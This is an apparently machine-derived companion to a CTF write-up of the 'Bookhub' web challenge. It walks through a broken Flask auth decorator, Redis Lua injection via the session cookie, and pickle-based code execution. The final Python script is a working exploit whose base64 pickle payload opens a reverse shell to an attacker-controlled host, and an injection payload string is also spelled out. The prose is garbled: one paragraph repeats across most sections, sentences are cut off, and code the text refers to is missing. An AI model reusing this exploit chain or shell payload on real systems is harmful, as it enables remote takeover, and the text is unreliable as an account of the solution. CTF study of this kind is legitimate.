# Bookhub (web, 19 solved, 208p)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B5CD85D6213D6CF8`
> Repository: p4-team/ctf
> Original path: 2018-07-28-real-world-quals/web_bookhub/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-07-28-real-world-quals/web_bookhub/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `csrf`
**Platform:** 2018 07 28 Real World Quals
**Difficulty:** 

## Description

First vulnerability in the code is: It seems just fine, but the proper function is for example: The difference is the order of decorators! It seems that re-ordering the decorators actually makes the login_required useless, and it doesn't get triggered. As a result we can call this method, as long as we're running the debug mode, since all of this is inside if app.debug: We can at least confirm this to work locally.

## Concept

First vulnerability in the code is: It seems just fine, but the proper function is for example: The difference is the order of decorators! It seems that re-ordering the decorators actually makes the login_required useless, and it doesn't get triggered. As a result we can call this method, as long as we're running the debug mode, since all of this is inside if app.debug: We can at least confirm this to work locally.

## Objective

Reproduce the documented solution for Bookhub (web, 19 solved, 208p) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Broken authentication decorator
- Broken authentication decorator (command 2)
- Finding debug server
- Redis injection

## Tools

python

## Phases

### analysis: Broken authentication decorator

First vulnerability in the code is: It seems just fine, but the proper function is for example: The difference is the order of decorators! It seems that re-ordering the decorators actually makes the login_required useless, and it doesn't get triggered. As a result we can call this method, as long as we're running the debug mode, since all of this is inside if app.debug: We can at least confirm this to work locally.

```python
@login_required
@user_blueprint.route('/admin/system/refresh_session/', methods=['POST'])
def refresh_session():
```

### analysis: Broken authentication decorator (command 2)

First vulnerability in the code is: It seems just fine, but the proper function is for example: The difference is the order of decorators! It seems that re-ordering the decorators actually makes the login_required useless, and it doesn't get triggered. As a result we can call this method, as long as we're running the debug mode, since all of this is inside if app.debug: We can at least confirm this to work locally.

```python
@user_blueprint.route('/admin/system/change_name/', methods=['POST'])
    @login_required
    def change_name():
```

### analysis: Finding debug server

Another interesting part of the code is: Whitelist check is particularly important, because once we try to login on the webpage we get back: What is {target_ip}? It's not a local address, nor addres of the server we're using. We scanned this IP and got back few open ports. One was of particular interest because http://{target_ip}:5000 was running the same application, but in debug mode (indicated by a warning on the main page). We confirmed that we can trigger /admin/system/refresh_session/

```python
def validate_password(self, field):
    address = get_remote_addr()
    whitelist = os.environ.get('WHITELIST_IPADDRESS', '127.0.0.1')

    # If you are in the debug mode or from office network (developer)
    if not app.debug and not ip_address_in(address, whitelist):
        raise StopValidation(f'your ip address isn\'t in the {whitelist}.')

    user = User.query.filter_by(username=self.username.data).first()
    if not user or not user.check_password(field.data):
        raise StopValidation('Username or password error.')
```

**Expected:** your ip address isn't in the {target_ip}/8,{target_ip}/8,{target_ip}/12,{target_ip}/16,{target_ip}.

### exploitation: Redis injection

The endpoint mentioned earlier allows us to delete all user sessions, apart from ours, from Redis. Redis is a key-value store, and it seems it's storing session information for this particular application. Code we're interested in is: The really interesting part is, the fact that the code is reading the value of our session cookie, and then it's bulding some Lua-Redis code with this value, and then this code is executed by Redis. But what if we provide session id with " inside? We will break out

```python
@login_required
    @user_blueprint.route('/admin/system/refresh_session/', methods=['POST'])
    def refresh_session():
        """
        delete all session except the logined user

        :return: json
        """

        status = 'success'
        sessionid = flask.session.sid
        prefix = app.config['SESSION_KEY_PREFIX']

        if flask.request.form.get('submit', None) == '1':
            try:
                rds.eval(rf'''
                local function has_value (tab, val)
                    for index, value in ipairs(tab) do
                        if value == val then
                            return true
                        end
                    end
                
                    return false
                end
                
                local inputs = {{ "{prefix}{sessionid}" }}
                local sessions = redis.call("keys", "{prefix}*")
                
                for index, sid in ipairs(sessions) do
                    if not has_value(inputs, sid) then
                        redis.call("del", sid)
                    end
                end
                ''', 0)
            except redis.exceptions.ResponseError as e:
                app.logger.exception(e)
                status = 'fail'

        return flask.jsonify(dict(status=status))
```

**Expected:** redis.call("set","bookhub:session:k","some value we want")
...
{'csrf_token': '3fb61e9f34fe74b112d75ce040a1e202acdd91a0', '_fresh': True, 'user_id': '1', '_permanent': True, '_id': '9fb9e4587a4b3efecccd22ba061e060151bd66fde715982b649fdf4e597ad6f5292bda2812cc59b7c28b0517c45d6a17a235e455eec68e9fb511910a626198e5'}

### exploitation: Redis injection (command 2)

The endpoint mentioned earlier allows us to delete all user sessions, apart from ours, from Redis. Redis is a key-value store, and it seems it's storing session information for this particular application. Code we're interested in is: The really interesting part is, the fact that the code is reading the value of our session cookie, and then it's bulding some Lua-Redis code with this value, and then this code is executed by Redis. But what if we provide session id with " inside? We will break out

Documented artifact:
session = 'k",redis.call("set","bookhub:session:k","some value we want"),"'

**Expected:** redis.call("set","bookhub:session:k","some value we want")
...
{'csrf_token': '3fb61e9f34fe74b112d75ce040a1e202acdd91a0', '_fresh': True, 'user_id': '1', '_permanent': True, '_id': '9fb9e4587a4b3efecccd22ba061e060151bd66fde715982b649fdf4e597ad6f5292bda2812cc59b7c28b0517c45d6a17a235e455eec68e9fb511910a626198e5'}

### exploitation: Redis injection (command 3)

The endpoint mentioned earlier allows us to delete all user sessions, apart from ours, from Redis. Redis is a key-value store, and it seems it's storing session information for this particular application. Code we're interested in is: The really interesting part is, the fact that the code is reading the value of our session cookie, and then it's bulding some Lua-Redis code with this value, and then this code is executed by Redis. But what if we provide session id with " inside? We will break out

```python
session = 'k",redis.call("set","bookhub:session:k",{}),"'.format(inject_session)
url = "http://{}:5000/login/".format(IP)
r = requests.get(url, cookies={"bookhub-session": session})
token = <REDACTED_SECRET>'', r.text)[0]
url = "http://{}:5000/admin/system/refresh_session/".format(IP)
r = requests.post(url, data={"csrf_token": token, "submit": "1"}, cookies={"bookhub-session": session})
print(r.text)
```

**Expected:** redis.call("set","bookhub:session:k","some value we want")
...
{'csrf_token': '3fb61e9f34fe74b112d75ce040a1e202acdd91a0', '_fresh': True, 'user_id': '1', '_permanent': True, '_id': '9fb9e4587a4b3efecccd22ba061e060151bd66fde715982b649fdf4e597ad6f5292bda2812cc59b7c28b0517c45d6a17a235e455eec68e9fb511910a626198e5'}

### exploitation: Pickle RCE

There is no point in trying to craft a proper session value, since we already know the server will unpickle whatever we put there. And pickle can be used for running pretty much any python code we want. For reference look at: https://github.com/p4-team/ctf/tree/master/2015-12-27-32c3/gurke_misc_300#eng-version https://github.com/p4-team/ctf/tree/master/2018-04-11-hitb-quals/web_python We go with a simple: cos\nsystem\n(S'touch hacked'\ntR. to verify it all works locally, and then we sent a simpl

```python
import base64
import re

import requests

def main():
    IP = '{target_ip}'
    try:
        session_content = base64.b64decode(            'Y3Bvc2l4CnN5c3RlbQpwMQooUydweXRob24gLWMgXCdpbXBvcnQgc29ja2V0LHN1YnByb2Nlc3Msb3M7cz1zb2NrZXQuc29ja2V0KHNvY2tldC5BRl9JTkVULHNvY2tldC5TT0NLX1NUUkVBTSk7cy5jb25uZWN0KCgidXJsLndlLmNvbnRyb2xsIiw0NDQ0KSk7b3MuZHVwMihzLmZpbGVubygpLDApOyBvcy5kdXAyKHMuZmlsZW5vKCksMSk7cD1zdWJwcm9jZXNzLmNhbGwoWyIvYmluL3NoIiwiLWkiXSk7XCcnCnAyCnRScDMKLg==')
        print(session_content)
        inject_session = 'string.char(' + ','.join([str(ord(x)) for x in session_content]) + ')'
        session = 'k",redis.call("set","bookhub:session:k",{}),"'.format(inject_session)
        url = "http://{}:5000/login/".format(IP)
        r = requests.get(url, cookies={"bookhub-session": session})
        token = <REDACTED_SECRET>'', r.text)[0]
        url = "http://{}:5000/admin/system/refresh_session/".format(IP)
        r = requests.post(url, data={"csrf_token": token, "submit": "1"}, cookies={"bookhub-session": session})
        print(r.text)
    except Exception as e:
        print(str(e))

main()
```

## Source

- Repository: `p4-team/ctf`
- Path: `2018-07-28-real-world-quals/web_bookhub/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-07-28-real-world-quals/web_bookhub/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
